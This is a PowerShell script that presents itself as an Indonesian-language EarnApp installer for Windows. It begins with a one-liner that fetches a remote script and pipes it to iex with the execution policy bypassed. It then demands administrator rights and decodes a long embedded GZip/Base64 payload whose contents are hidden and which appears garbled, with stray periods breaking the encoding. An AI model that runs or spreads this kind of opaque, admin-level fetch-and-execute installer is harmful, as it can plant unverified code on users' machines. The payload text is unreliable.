# EarnApp Windows One-Liner Installer -- Self-Contained (Zero Python Required)
# Windows equivalent of gf1.txt (Linux)
#
# ONE-LINER (CMD as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -Command "iwr -useb 'https://raw.githubusercontent.com/joykomuslimat-ui/REA-Earnapp/main/gf1-win.ps1' | iex"
#
# Local CMD (as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -File "e:\Project\REA-Earnapp\gf1-win.ps1"

param(
    [string]$ProxyInput = "",
    [string]$EarnAppToken = "",
    [string]$AuthMethod = "",
    [string]$DeviceName = "",
    [switch]$ForceReconfigure,
    [switch]$NewNode,
    [switch]$NoKillSwitch
)

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host ""
    Write-Host "  [!] Jalankan CMD / PowerShell sebagai Administrator!" -ForegroundColor Red
    Write-Host ""
    Write-Host "  Cara:" -ForegroundColor Yellow
    Write-Host "  1. Klik kanan Start -> Terminal (Admin) / Command Prompt (Admin)"
    Write-Host "  2. Jalankan ulang command one-liner ini"
    Write-Host ""
    if ($Host.Name -eq 'ConsoleHost') { Read-Host "Tekan Enter untuk keluar" }
    exit 1
}

$ErrorActionPreference = "Stop"
Write-Host ""
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "  EARNAPP WINDOWS ONE-LINER INSTALLER (ZERO DEPENDENCY)" -ForegroundColor Cyan
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "[*] Mendekode payload (native .NET GZip + Base64)..." -ForegroundColor Yellow

$PAYLOAD = @'
H4sIAAAAAAACCu29.+3/aRtY4/Lv/igll.a2gMNnaSpvRxG2KT.hI0vfAxudjfx48og.g4IsWAnZ8Sb+399z.zlw0I
41AOE677/Ot.09ogzX3OnDn3892J.++/YC92I1U7ioBW1.hlde4EXz0JlPw7Xv.2O6D/kCDrO2EQWs2.Y++8YDi9id
ir2PdZ.73jvbe8p68dB4Prs.MTu+vPQGnuOrUi+d.YHjjDedj1g5GXuCy.yvV2FZurmQ2cHrE5.b6QCf7ej6WASQXv
Q.DLQtKzieXxv408gd.JqOANbhxoKG3nu/X.ejfefDBmlU73+gnU.hj/PNtjJfnfzoHXE.IufSFS1lhiknV3Hh.gzO
b1d1PLjTgx7Cq.ztw7D9z5eTwbOnM3.PL/xgnNR7HwwvaIm.odFf2Gs3iHGK0XBS.g0K1er3OTk87+xvs.OPDxxffU
jxeMmBPJ.rh+JEc3m3jSAEbXi.+bR24AUTNoSpDeb+.LZtP1ficwWAaB3N2.7Tls6sTzcS10LwEK.xrX5dOIGbJPtT
acT.z+VjqjS2tv5GZZ3B.3Lt25WrPwumn2w3G.qwTutRvC4lzDqkJP.Qy+aiFU6wCpUlkW0.sDTy4HbuXbnYapO/.r
A3GTjByHx7oZk7o.XFXWcCbvAbKh97Ny.F3vsBLN4znZZqbRh.vhXL1KeJWd7D4o4P.3fl4OrS93XevvYF7.5MDs9L
c09bPyq2k4.cE/cwTS49EZx6KZe.H7k3R9Nh5ukU4ZKD.5Vp1ba3cDsNp2Brg.Zndh69zQDQbU3d40.mHtB7JbWcI4
j2NNI.KwA/UKbn+W4AEJGU.fX/kzus9N8SBd6de.MD90AmfkhmfNZs8d.xKE3v4XW5tPB1IcG.RGnzef925kLxvh81
.ttfWLuOABscOjl9X.yldVxj6zd1Dcrb2Z.RnNWev/DGStflVgN.lsMdhQCMw72pPw3Z.P13fn96wu6SF47e8.gXQL
j3NaeB26sGta.A+9aJ0fURKqBR4WH.0D45sU7iHzktnLjD.n9l8HEIr5Su9oTcn.jP8YDVVKuyX2A3u2.Xc02tXfr4
GTW5uEt.VPIuWaWMdeqnHVYD.nMjkt/qJc3PawTnu.+YBVeMN38G/gICr7.fLf25mRNHzxgYliX.VrfL3nWO9o/f9Q
BP.vTo9OJCHu3ty/I9/.ss5Rr986OGifEMIt.2ceXaldhRYHA2BeO.cvc4ytUx7BcNT7W6.HUv7+044eR06t+nh.l+
AQvGz12nw5EfCb.Hwjgnat9Z+58kEeY.LgM4DC87R0yVpZof.LrwAXgCA9lIv/Oko.gjd7r16fv+octLU3.hKjqeHb
hPeLk81dG.zTj2hvX5pzm8Per1.DrV2O0cfgii6wgsB.Xva3e8x8qW4rUQI2.BS8zrQSsJBSqD32c.Tq/dP+2et//R
Vq/F.VVKL3Hk8E410e1RE.NOIG183ebTR3r06m.0/kH/nFn+4O4QbrT.GzfsjQH4P1w36lsf.Zvg9wu9y0KdH50et.
Q74eyfpuwatX785f.nxyfdvVXCcbCvYrn.l8+Ppi+nV1ACcFzt.+OIj3EqMD6Ledz8B.EPdfPW8Hg+kQsGil.fOn4E
dyza5cAEA5e.xuUhA1h6UaGV3mA4.afiN21cFsCd8iQ13.oD1GvxEjsX26/aZw.emqEeVmt6wAVAY19.YcfxvHYE1M
ManK/v.WO1Bf6DBXr/dZQ24.AOmygcHjbfM9m8or.Wl3GeAR8PAL8Jq1c.uVcw4No08G+rDz8w.WDFWOnSvYmfOJuI
W.ciJP3ND89APJgeDz.hi6wn1kZsIT8dKo+.vaNPcBcdtV4etM/f.9uA7ISj9tkKMVNoq.ASJyYT/xSwO+rJUH.l6O
DqTN08Qble722.hpUrfTeaiz2SB7DK.UV0tmM5Z5v7U3yW3.uoSIcujcQA8vAP/h.19fuvIa3Hlx/LNUJ.q0nYYwiI
8LXF0hcl.YrJp2AZwlPDLe6Ge.iDSDyZzX+6F31Zs7.4bzyHmia8Gzr06v2.q1dVet4OhpXS72Gp.qirSklHl2hXh6
vX/.rXy4eVzdrdR/qJbX.cQFxFu/Lh/jWjd43.zs6wH/l1+4zxyfHf.1ByWXycMfv7muNdf.PxOXhfa8e3wCz6va.D
Ez0anvK2NsMwAAp.G3lXM7ilhlDwKp44.QTPvnrC3CWtnGXG1.aT4V4y1X0hM87bVP.aCLQViWO3LCZak8U.gNvrzn
aDvRvDYJJt.hBaOfYTKE9cZqjG+.jgMHZibmDCzSr6zy.Tyg0g6cekMtIJl45.UTxJCl04YVxl7/+5.GZyVzM0WXSD
Myh1/.fxScreubQWOhA5hd.GgKkSjVVtpsqyxfM.XvZUHlXrOmafase3.JOAsaeydpbFuq9fL.NsafLmrMQAvzMHaN
.18dvCXPRmk/yIbGe.rLc8GXccu3A0oTqR.C568ymKQYicDgAq2.0sChDCB+BIdiGE/i.YNTMJTRzTsUY/jZn.03Be
WlagiUAfALvR.nDlRdDMNh3lViMB4.2tzczNR4saQ7xIDT.cZON/OmF49fDmTer.+8AhSoLoqrnzdGur.0URwaWzvU
LtPnj5b.RNAtXlyTQ9PO4qF5.yvhalzQEaNbUvulH.geBVK6hQL1+i8a+w.SMZ5LAOzg6yPIFhO.Q09nItdSRxYK13
G4.a+bxVCwivu/CYqfw.Ajw9hZ3pBJfTDC6I.PdmwLMJq0cz35my9.ub7Bti0n/D2UBpbs.NHCjgTNzkS7u0QCg.K+
/91lk17yDHXn2P.5AO1kcu28RQvbqoB.J91+qMX5E++S5QCe.fB6Z22NM50l6RakC.jDm1ojRcepcesajR.yEM3GhJ
M19/R6m/n.13+XV/+JVn/HVj+F.j2CGNTgZ9Fe/E1q1.fzm1/2zVfqp/qJ09.Lq/LUnUiLqJ33nxc.Wa8DmMrnQFwk
TyUE.AfPKSnR2BJr0hs6E.XTs+sCrqXiNJF2xq.zAAtOGw4vXI8xKN3.a/ykdI2RfRjK0bwH.puSMXvtzpHWNR6M5.
e/b06c5TYyQI9mIk.QBvFEQMsOXFYo0ZF.VZcV3B+dtHvHpymX.TLzE50bzpwKzsSGi.CIHdRE9Dz4PL4sIN.4Tn06
vAJAoWtpGYw.dDcUQq40WQ5jvpoB.s45kOe47jgM7gLsK.RWN7Bx0g7kPgN5GE.1BpCIj7Za0O0tJB0.zeJF/UnrtH
9cO+gc.vWWtt8AnSl6+ctzt.dY6PWgfAdvCNHnqC.PJu4XCi3kDoz7wsJ.HVwYWGsDhQeFa7+w.9ie8KvDTG8DMbsg
4.MoBFBywpZZ9wK2wO.nWh8MXXC4cayq8Ds.mUDRh02K4O6Emx1H.0cY1ZXDI4gmL4Oph.lQsvchhtUeAAhU77.sC4
ZYXy+Xq0v67cM.u9sJzDuGRMp80nKC.73nvu9SzIOjoaPDq.HBjps7hmjMsjJVA0.Chp3AAeGRIKYuQaG.QXqwR3Rg
qQZsMFMr.DpA6iwisN5gc/NC9.dGJ/Xi0ZjdI8qGE+.DfyYzIKZAk39bRbR.43kyAVf/pnEPzWKy.JM468x+g6z933
9w1.4Xf3TvAB3VNB+MPD.07vmD+KH0/qptnTB.E/II1EDCvNbcf7P1.BvFb6/zpPqvogiuC.CkSUj1EhUF1PEPv6.f
qdHFdYt3R5Ohy5D.Pp+mkK8ykNKyguqC.dDeJII1ps9PgzpxY.rjRfFz7oUzx0ghiG.vcmM80XzfXPy7eQn.24DIev
PpTKh1NiMu.pI4AOQDYf8+cqwsP.d4U5ke8BRnAiF3np.KizjyT48RX0WvP5m.YpRgNHYB9SB+Eoqn.75kYIx9i5F5
BASeE.5R45IZMDxCF/D/fs.TeADK4KobuCEJHb5.ju0DWrvw3UJwgFyP.7154Yzj449iPeS+9.vUOB/ukWC90IKQYW
.OSjzwWPAFQuAL3wX.7rBkkI/oqkIxidAG.sFKRUZSs4hKJvHr3.aI5InHgmZHi0HkNr.J4BxEhFhxEWExTrZ.0KWY
KCU2Hmz3kBPQ.nvX23+rf4hnOKJqG.JYXqEU7VRGEsUuJo.HzUuMqA3gGUoSci1.pITA2NEQ1bDeRTx3.hzhcoAzcc
8AR+ErM.Aj9qE9zZLuVJrWhk.qrMFw6Jlr/V8153B.HqCUbRgBb4E7eOTO.pZYUWrqEmqwmP+wT.vbjRjS98b7DRDb
1r.GBCr7fPr5jieXyCW.5/oq1iL1irX7E0A+.167e1UmM/byGW2LG.EjFzzjSVQPe1OV7e.iL3Ou7Ebukqch+I7.AL
eZ79zSlki+UOw6.IsQvLG+USwYFc4BF.Gbq+C3+26vQPoObK.iSassf1cPNj+pRzg.RZNXMSm5vKJ1NxuI.rN84MyC
IpbqCY6qP.gMWwUcAll1ycAddJ./InfTAHcYqiJ5rSs.JqTlWhAlb536Q+Sr.KrqkVWpKFiwQpx+r.GRadmkuYczkQ
gzUX.20GCf9XVAhhXggeg.mYFhgAp8/uakqesq.YMgLFCuNEcEDuUvk.8NAbEbmpK+jp+hF3.er2UEEOAzWHXALTE.
ZYuX0sD3cFngBsBb.WrIMqKkUNMFv3R6b.ojodSlfXyvD7vLV/.2Dk673A5PNcGCgH3.cAYzQ5pQAH1/r4sP.XH7Ya
gfTgeMT07Wz.8/wnQqwARW24EOCs.RuMcrMq+JMuUOSC4.4HO3NRyGhE4SrvBz.Y2PnrvKhLj5VP+/c.IZ9IRGWmms
ZPNrZ/./FCns6V67QG0D+ay.2xocNCBzGpqEm0/b.oLJT6yTLmB2v6cLE.ngsMIW4JoM8h7NME.vlY6gmxomi0C/1l
j.0zlgurmHvGTtBgXH.sIbIBg4d/V5NACBR.vyYEQw7JsoHUux/D.7c0JiSpXwhyfdF53.gKFTe18exKHf/uQu.1Ol
hGa62Sy5HQAL8.dhzP57OoubnpzLy6.N/Mub+vTcISXiXzh.DZxg7PzHIx5OfzEY.uwPgf+pwXP4DnAWA.OhZQF2AC
lnKfNEQh.hp3haLiGphRMuVBg.l/1e+uH3UgkQw/eq.Eqs9YbXLCIj02oDD.dg2tRwAvsqfw7Mr5.RN/Zc1Z7CwQjT
lWg.wyyjc9ACwvIfnf7e.8X6biP6t9JC4JBqh.dpdLtfORVKZ1qrbs.SBBXZW4sVfyZXcBm.TVJCcY3JSsvRaKQ3.A
6tOFY003rkXe4Rs.0jXqXbHY77XSr0m4.S2/48QMEctZsAl5p.X83mt9AYvUtrE8RK.Yav7gp6VskF3Zl2t.b7FSUt
KoDpwQXemV.TRlWXoeJMKlPJDRJ.Ga7SB7fOum7oTeDV.ZBoQ4iCZD9BjwCPt.H/VItoQ4Rh10bohV.bRoTKn071mk
HWSfP.meGVdQHkcOgB21RB.u4QNpijNDcbtCjbY.VHKmGUuCb6iEFkv4.Pa7vbWasfMWAO7lw.gaLXMSxHjolhjQQ8
.uCh8t+dcuhVN1u5v.JJL3ISAk7WugyVjS.6mcsKlTPRM5wAoOe.1g8AHKAMijgbW9sk.8MW9pvZYFAMvxvBO.AIw+
AOTr1ks/sxCW.MwwEnNL85aDx9uc1.aVb3xaQ6urw8gB2D.HqGZHQvSbBhYc/vJ.FqsBcsWlYrUpn+My.xAksLCJOY
eZUwp6Z.+8kDak8vV1qGvTrB.9XTi1gC3oCUq9Mtq.p6EnhgJIF/eTDwhe.RO5LIE8HXQcoMliz.Wp9PByhbPgfNKo
5Y.nrUsCk12SfLe7lBe.1xJ32ClLPoYCdCWh.jtfAh/sJf1/+jH3e.wdk/14jDcjQIvdl8.3wulKqHb69EjvM0J.9+
kPEmkMwSNSdjjV.ap3AgojNnXqDSTuj.ROqsAw+ef3Vhl32k.Do+gAhpJVNQUSsnI.pCVVjTPJaDWVWDJt.aDWQFDk
43msdtLrd./Va/JStqdk9YsJrl.ubTRnRODtYz4U6PW.j8DedHYrtiqZFTfD.4rtmwAAOCuXhDpBe.XGztTyeOr0Ah
BaoZ./JLQRDS9wWBz4NHH.2nZ9+0mtsdWojZ7/.9OPgR2dYB0KqJBao.3z7s8gXhD/FjIoxt.f5oBtqm1wsEYeQV7.
FfPhufuplEBlHvyX.gwvBIOyNPX9Iq2Rt.6AStOmHmOE8UGZfU.5mm0eR5fgAJSg2uG.q+XZk/VlW2rKvoML.gvuHG
HBOpxo2SHdL.R1e2oBQowqwFwAT4.RIZksY7WNLgLLpI1.sEKejlAs09mwb7k2.yeXYRwF3BNepxoho.AJ0UkReVVI
Tt1LeZ.YYloxyH97V4KhfS3.o5UwiGnuuLFyNeS7.kVWuOVfDZ0++AXaB.CS1CLjhfsuK0oJbE.8eBB8MvIm4/jC9K
m.ffroRCiYjzdVH5sh.zAY4yGjTB74+mm/K.K2czb63SWCTZCv4m.EUIWwEvpytqb7agg.bpovPOqqncxJV33/.sPi
8W077PDntL5Ha.vE2gfvVTP9dPvQUm.cg69mNjGguVc+eAn.s1h8+rVyWRSwwxJT.Y/v558bJKRTwjlwp.Fp9f3YbZ
QtiKdhYd.POhF2kanltlSMl8+.og2k8OLyOg9zqG9u.bupiDMAxbl7EAPnR.Jn9S26o3ntQbmRMl.yvPH/EuRI2pU0
x7P.Cx7Pm4XHUzaTOZ36.Ct+DdCBctSLpcMNJ.h4cY8Cqkw02CTJI2.VkcjNzoaWQrieumH.A/McVMXXbCMPqlZG.U
+Ik5eMobaJiJR5m.jnrnWcT3JNHOp70U.vSCaO74PcFIxxCO1.//mtffILF5LgUM/h.K6LBRv1HuGqf/miI.6of+3+
H6hteC6T0B.zCfcyIjpVdjBakGD.4lp1u0clg/ttbOXP.mVt38K6FfQd9QfyT.eVC/Rm3H1JSrJ/NK.xCiZGlmJNy7
2b/iS.hW505aXXtKkaLmnG.cIYERnm5ZMUwyStd.FvN0i36Smylh8nu4.XYmzAb5NROMwh354.K/xLxKg2tF0Unxv1
.Zz9tlwzTHlNQIyxF.fWxsN9nPi9AbjedD.Z+7QlgIozb3BpglI.YgwJKZt/i8geNC+g.UsHG0jKue6+wTWSe.wIno
P1vEsh8ZK2/8.IelujhQ8I5lJlqEI.AtIg1PSa4Ng8NUKF.2rlAB8XAcTCMxwsw.BId2Ig9e0sajtSzb.2z8izJ+hx
TLiVov8.EEC08v4Qduys2TxB.VXpl4UZtssbhyw3W.AEg9fFmVCO7bSJmf.kJSZLAy5Aod75rAK.XKrkEcGkiVXn4O
C8.967T33vDvmeGZu3h.B5ciLBNPosz9ovx/.Supj/cKZlJZYb5AT.gRe4GttbSnw0dsvd.N4KrLSXeGPC0az5F.c3
l4epoq2+r14Ok7.+bT9j257r9/eP9/v.nMAHWLFdQ4Ugi2XW.eTcxbyutcc19SqX5.mSUTeQwYS3+7a5RF.2JXKos5
xHZERACPZ.oLV8n1qoqBXcSJqF.j8r3r7pmEhjkMzl3.wpE7PwfCCB0nNwxX.y3M8jfR84XbgMdrj.YKecQJrJ1n5D
HctT.gP5+7HvISEmDILIA.u4odBg+A1oCjjLbB.3HPi29mh0SC4I30y.lPosasBw9IFwxUk5.KcPlywjG6zA6ida4.
fjCxcsLLUuI6LPbv.2Lt2cBuajGzLatwT.JILblBtQjC4b50N3.MEX5ejTGI54TqOEx.u1wUkEE3V3sszdmE.PqNez
BOeewrj6WGs.qL/w3vHRq85rOIr9.N4ZzMLZiugGftA+O.W/vnrw5ar7Ml66GL.lwl3+ZXOuNliWZHY.Wrm3/za/Qo
5xmKgK.MKHP1qwqvJt7p932.yW+d3vHJOYIQlRH1.PmgABKXF4Hv9/ePT.frZwMm6jLFyaC8qe.u6Fse/+od/6ytfc
W.7jBabXOeQXR+4Qwm.cDN+BIITm2+dvG4j.Dkz5ZvP2DVwCbR+/.O6KdsRVOYZg13cNZ.rZvp54wFOl2mL2zj.p+f
1BtpgNcT7w1bv.rfZ+++nT+vbTJ2ii.ZThKp3vQ3aUBpvon./zzfbx+0/imKPQWQ.fNPee3sO7BDsW+sA.Hza21sqH
rX+cv2p1.DpIWt/mawtUCxFhP.PHxRKT2v0z9OzNK/.UlW22u4mDunyOssx.EzFfpkxFzJd2c5F0.C5ecYqhfuSWKb
cEl.SE2EI7gP95KJcYMO.+R6WEe/ETreXDLyq.3r6FBei8NnaqpF52.T9q/nfO7lnbTeHnU.bu/DUW1p/XKWQRZo.d
887+//Qm95S79QN.fb7XgpU1W0bF6Hm/.Db+Qokx1CwMWxtnn.WE5RxnYJnDhQ9/F8.l8jB9H9PomUcJKrz.q2iUyP
i4e3PpfZlI.z30y8BRuj+u38FM7.PKwNh+zNm+bVVTOK.1qsYHCMaZVxXqKVE.yc1aw2HaJzuFm2q/.OX7siiEUcdM
2rECS.qaElSu1gOkLaJZnk.DLrcIK+lZ09gys6n.l7dzIuuebj/Zfv58.q5BxEzaSsWy69IQg.ilOaWGYxa6LYdajJ
.OfNLT2e+1Ois7Ncc.rlEp+ZKWl7zPPr4B.zm1570lDX8hsO7Ux.YgpLdyDPfilro6NF.ikEeV1BxKbdcg5RP.Lmby
ThFmFdz2VXiA.AgcW+3PN759AJ0ot.TrbBwlNLJAehc4Nk.LooOeCfVFJDwgaGd.mSyLox4oUM0GEBDF.7hFGgHOwv
qxcEZ6B.vtlaVfcfLH1H8gzb.gJYHJkgZ8tGqL4hT.kHEWwt9y/3htAyJ6.DrAK7U8zQGPukKOz.Tjc5uN5Mt9yBrw
Xt.u0xLnHzMDS3mHPyi.QJnaXM4rfj0IVjWv.ZDL9H5pyLW6ITe7P.LzTLu4JA+wCwmAM9.Fj523YrJcOzIjdoY.X2
9WylbQliEjTrKa.HendJBdSHsYyz5fo.jJjnJSPVIeC+EXBk.A8uZ7wSKNmhkJuu9.APVSny7KoLu0xfKE.RfoBk0+
bzU6EVMNx.SFahFSilgbzycRbf.heN4O+M2HlWNIRw6.E7dGTOdp6CcjGGu2.ejPtc6w/v9G+RIBr.eOA17slfMnBE
rIOb.HHH5M690B8RouWKu.BawgBiJJP5zdVF+U.P4/RF3F2V8piM7PN.pKA+Y/L/Gd9GQEH7.rwGgbpxbK6VR5u4f.
yr7/hL7W9gH7kI8T.53u9T6wkfEo2t0qs.JqzdXzlXnn/L3buX.2PlnFXPZE3Ne76CR.66UzALjznIjMABO2.CWkWW
6UjAO4309ny.99CanEUpdYjNgfam.oVLOvfiM2k+crUfa.Fe6jgKt06AJUDNhj.Y+Di4V22zaJ6RtqQ.HNpDA4IX5g
LKSSZs.BbUjJ5+yijRWWZU1.n5tVLjvB0P2UNM/9.8Hk9j7/MI8TSI08s.5+8yIHsynFGQUGCc.rNA6+KbOKH+eQ0p
B.CKH567AxyHigZMlg.HXOYSOLEjab+tcCM.OvGD8VrSxsvqYSGz.ejlAVenOtp0OjDnl.JrAfRNwrANk5MSe8.f5I
hLdsvEzmR4zVB.NrR+Mw0n91t4HKk+.L/xe73RFX/2pCFGw.aPE53Ovrj8zpy1sM.80AIRSc+tUtndLMh.jps4aNnA
QkidYuwE.+jK6yRCJho8flibv.Pi48Uv/bfPwS+lcg.AGQUDf0cbxqWI79d.GBG74nixwTqvmGos.p8MMTbVqH3ntp
oCf.lAUIZpnVT5H+2fne.cynNESAL3I8D6j2q.8C2ex0HH3OV7O3Zm.Kq/i3Mlpg0ED5YDy.y7b6wmNTqKEugorc.E
Utxp9i1pwQZWps5.g9IGZvgCWLrOne/X.db1t7XoB0BZfgj9y.zveapI7PKjQk8nGT.AQChGvd5M+Ccx4xV.kP6nwn
VGAgD3zUtS.AWhHXuO9U/qDDGZN.XWhokBWlOGNBrLSG.zgxNwQp7iiP5Ekf8.AjudJYQFt2QzSOO7.RbEjaWCj2Bv
y+JGK.ynsNj9IylhHNGvib.N28PDpsfev8EADj8.sBeHIYwXRxtOfUBb.H0QcguhDfzDzZh+6.GATbRe3oB9V89IE6
.NSntMrdOOYq4eDrN.0msLL8Zi5eC1RpSl.AtAwMzec3zKzvgx+.gL9x0G6YE02inpRY.YBmCPlAAMbTDXFId.RNwH
kldV5J5aBo5R.YN3VDVqQearWjSbd.KOUYyUHt8W6aE9DJ.dUmnn2dodMU34Opw.hoFDVrataH88mDHN.Pivh0Sm6Z
W8G06yo.Tcm6rvJ5EKPBl2+p.OOSrxRnlj9wWDhYT.up73pzVuoUYxsCRn.V+FrWEV2dwag8qSA.NAS7rqSxwgbvr7
BE.BBiVSQ3akJE9DDy0.9t+AM3r3A+0UxDJD.VZgr707TZdF8CtNK.1scqFE0j5mWYOXRu.hH2kRUSa1hLXTpyb.lT
QRMkIpdpERd8pL.QY3hi4TLV+H0iiDT.qJCIUrGmsBvkoGpD.hxobAGVyxO3JYIYJ.WvAIxnMwA6d9qQRh.AFvXq4I
Kdo6Gqe48.DSmFdEecxkoGJhEL.h3L9kYqXOLc74N9r.4OkxvzCHUS04iaXY.zzA/zIBmASNEbybM.5DYv/TgaD+HC
ymW1.rAhKgGet0+1PO6i6.tDFH5YsU667YYcCX.6EXrEu9Uf+1KPp60.i4Iyet8KQ+cWLQ4x.tQeWvagaol2uMn3/.
0puL0VDCiP70FAa0.sw3FNzJ0phw11oSB.dytS73rt+OaoU63C.EPnY3scets5rFBpn.JW8FAvcGy1brUjhQ.qWbEX
e1PAz8eukMk.Ak4wP0kkF/r92VnZ.5W/3vGGoZOXfyVky.8XYIFES0udfZP0Er.0fmURdMQlRVot+NT.4C1OYoTUPH
MG4RQA.XNLbtTTnyteIgg3A.EuikrBbqI5hzc2br.CE2URGXzdJIqTitv.UYZo3VzXCOoZycRt.MVoFc07vC+rmrIP
g.8u1F0V45tsyGfN3Z.1hvyZkfxFUuIjuT0.yGkkZYlRYapTPgQZ.LkTC/pbmki0ffXol.fmC1xj6r7GAIO9EA.3A6
1C0SFWiltfDxK.G1c94kh5WRpKUsiF.R5wc5MUfs0qldkFb.iQWzPWg0VwI1QJW+.7/b2YrjJrzhtcfbi.MyMVn2r6
Z9bmkT2w.S11nWxYQvEsIVrX5.xRDLU1sYenLIB1C+.csORqJSGV++agJU3.m9Gg84pyyzk3i3pt.75prsukSkcXe1
xpn.GAgX1qWRuYzlGJbM.XjasFgAetNUapO85./o7bZxhDyOldjVA1.bFWMlwU+SNZL4kp0.tpmGZHdkXUbeTWYZ.j
eUSjVii8VCnqNMs.VzLoWlWr2V7qXeDi.l3LUqMmSudo4WDIv.WeCx8rjSchuIUjXf.ZU+2f3ry07Mft396.WjUJyW
JzSCHWks0q.gZoyRcKzmX9bS8z1.NEsiLqTXVZP4BPUd.8OxiOvXhxggwlOHb.SCsUSo1Kcm/n24TJ.+mtpJM4fZzb
dNIcj.BdtQhFMspTf/oaLv.pUm4PyJyoCl9MCa9.q03ZVEwcsNJ7NJfn.1vJn7GgaOJM5rpvF.ln6rWrcBNIcUATpi
.94CuQ9j7LACCtL8S.Eu6+wH7vapuuxRLG.imQpZEzA4JsEidF1.Ih50VNpLw4IBlgZG.VBlOt972O6/Qg0QY.o9OC
k1tGPKeQwR77.7XDzoN/bq9q4scub.3vVA8GIqeOfhLIKn.pQKcFq8ujNjws2J8.EQRPeMw7hEAmghQW.6UJb9nvCV
TvgkUT7.YbyAQtfDtvH15vES.QzwOFCvQd/yYwT07.igVUUhy4iQtzBKxl.h95d9tKfDiYinZ4e.WVjLM/ioKnp868
bB.aBT7sMfW5nZ5Y0MP.b3tkgTVykrBWUzRU.MyM68HBWQ6/m0GGa.jOMII0FSVG1hnH+6.32WtHnzptPptAD3f.uc
WoeJsU8xv6cq4w.AB76NwFQXXsIdQTe.cugMQA6T/I0c3QHK.iFRKI6lAR5v9vW6V.0YocHx10jtrsysXF.9aR7wNw
JZuRKEThj.djEdTMNHamK99uFp.izlAk04wDYjvoFu2.x4JpUEMHA56/8Xta.V4rkiBkrQjafzh2f.TX13DBsWYh/v
XnV5.ow+FATkegHH044B0.3jQSssIWdH2tsf3M.uHzQKluKxWtkVP6j.8U6amW9nri1BXgGk.EJXPu2lIYxBu7739.
o/H12U/SJn2z8Yye./LhdbzzjD7Z5f/jg.uVZke/uJaOMJfTVH.sbmzDQMRO9Ooc3wU.uTUvqA1RdNdE4MfV.dyfIQ
0TARWQAYoNp.aTM3KIK/746cwS3r.7b/lQRb5jssN5lur.oE7zObtyr8RuxzPn.1oFy56dHnT00wAak.OBNmNwwesQ
tS71Jv.It4YyrWe7lRVbIOJ.O2x/clMBToBe7DuE.5zEw8M+MCbm88tu4.27CUPTp9/gwKSxl+.4oTCUIoZscqn58+
q.SeSk9AqV7K22W6u0.qi1yKW+Uz54saO8e.4yvWnjkyHtBlzS5v.0/bFoP3m1COX+kDv.GttEETP5CxzIWmKX.c5M
98HoMYOmhUXvb.q2H7taPpEZ3sUhYx./G4QGDVutEpZLAXy.ZjVxG3D0XZMLQeNL.1SbMIQVeGWxSlAq7.z/zwWH3r
2Zk2MYCy.ms3t2iX8NJf/KlUL.TV9d39t11jo4OH4n.aKF56Fx6E8D+FG6V.8jRJtMHvHkdI9ekW.0VyAUL2u/H2qa
ysv.L5EKiLoWLu6ihRUk.sAkaQnFc6FbCQAdi.MfzpdIbOVUy7J/HS.3ONhTe49vwPR7tdO.MgMhqWus2WzAbfW8.A
DCImT+RM8c8zt+z./Td7wLT+dnjjhC47.avXZJqPIMVx3HWIc.Tyzx7Mfas+f3X4zW.0cOuQ3LRFzkC9xgx.Tvprh6
yyBSMtKSZA.dn+wi88onsKzFfbt.qdw3DNVcITKUIJRb.ET5mMmIzvacw5kk8.53tvHLRVwyE/2FIA.patbQJZw8KV
Cmygj.XguOsYh53/3QfzJz.6uqrrgAr8Ja0aWwu.SFhgR+PPJBxwCk1j.ICYuE+6NGPyAezey.CudqhkHEgyh8rztp
.h9yyktLocfbl54SQ.zPIq3+u0KYDX3Jkl.HAXwHMQaftfAj8Ds.RI/uDXYwtRpM61sc.QIVBDJ2vdjhLT3dK.3wyr
wLz6D4hY6DQ9.5LzE7v8oYQw7ENwx.QJf0Fm0m4RwkfCXB.1B6LYIM8172CNS2f.gZAIFbVRVlIjvcLj.rz7gNMClu
/EAO1KS.E+ZnXdsSfWqroIDn.cnvevjntnfZSso3l.YgxTYoGpelB2guwi.fIKLhHJgUlVeAR5f.uEPn/udZpZJ5oF
PN.6WkZTSB1zouB+E+w.hijmRPmhLoZaLLbK.SBINcYpBWJMgJivU.ehCZnX2Qgt+wCfTW.rCJhlLWuWYXAr7Ro.FF
yGWkn1yUVvG+zS.TAhWZ2+c4NYhpuGx.gK8cGTC8T7BGAmyP.8WLbBIpxE67geslm.DJ3oHbTkSn+UgP0h.FQRZIb0
5X8Kk/cEM.18t0ezgOOzNpbz/j.uhVumM3joR2ioOaJ.FqMqJdieD2a5+RLw.oLrzqA79pvImlIFR.JPfCwaz+0h15
gXBr.qWhDEqMhMw7xR9O9.TifUgBPWW9FtMHjn.eHOAl6Hv1vHjceBW.khlssLS5HM+GM6GI.6+Q2TyNpY+o8MQ4n.
rCaCa+pOOoWir5Mx./zodeM0AVqq7ppMl.jkGJk+lddrd4dgi7.i4TYKLv/XtVuRiZ2.n2z4K8l+V/nuGmIf.a4QFg
Cm8k+KAhEeU.Uq1S/uzN6CziMdQ0.lBbPpzVpTrpCtpVc.YzgZs18qOmWbqqrq.kLDE3uXoNERvfsMv.klaC1oCVY/
RClF6O.41LaAOSb53pR6brN.IFgqkLM3u36iBXam.ZxHhhMzTMVyTLobx.Sb/BwEDpZ+lUBrvs.WbqISmyAEVLSL5M
s.M/pK/15Kl4tp+aGU.O/tds4OuLor8x1PZ.VJJlqX2cwjaUfg9K.1VQ+G0xTs/3L941U.A4NcB4LEi/xYeHaL.zDQ
LrcoV6jhnNS9S.tmCHTuCMSFdUx7yR.V+RGWqdQSifuYBoO.eer283r708Cl5Lj1.Q6DnoI6Wzbh8nk7f.fle1mbwq
E9dM0lDN.Ub2SzE0sGivl546B.ddK9GqZ6Bu+KlaS2.BCxYiDiyTuYSQyTh.DRZZoee1iwCA48c0.MDDsUjYsYbF2X
Lkx.SUqJvMgKGae2PTzZ.tfaISPTPfxKacyn4.o4o+9N6MrnNm0Agi.4s5uYs8gnqCND/ub.1gw3ElpLYUM4qm2B.E
KHfIsjPRJfLIn5+.ixRWfMxfm8XKm90j.h5U3W8mBFIrnJ6yy.xNrMhUvKUqn4Jd3B.Lx0SSkucnXpVf+NE.7U9eyo
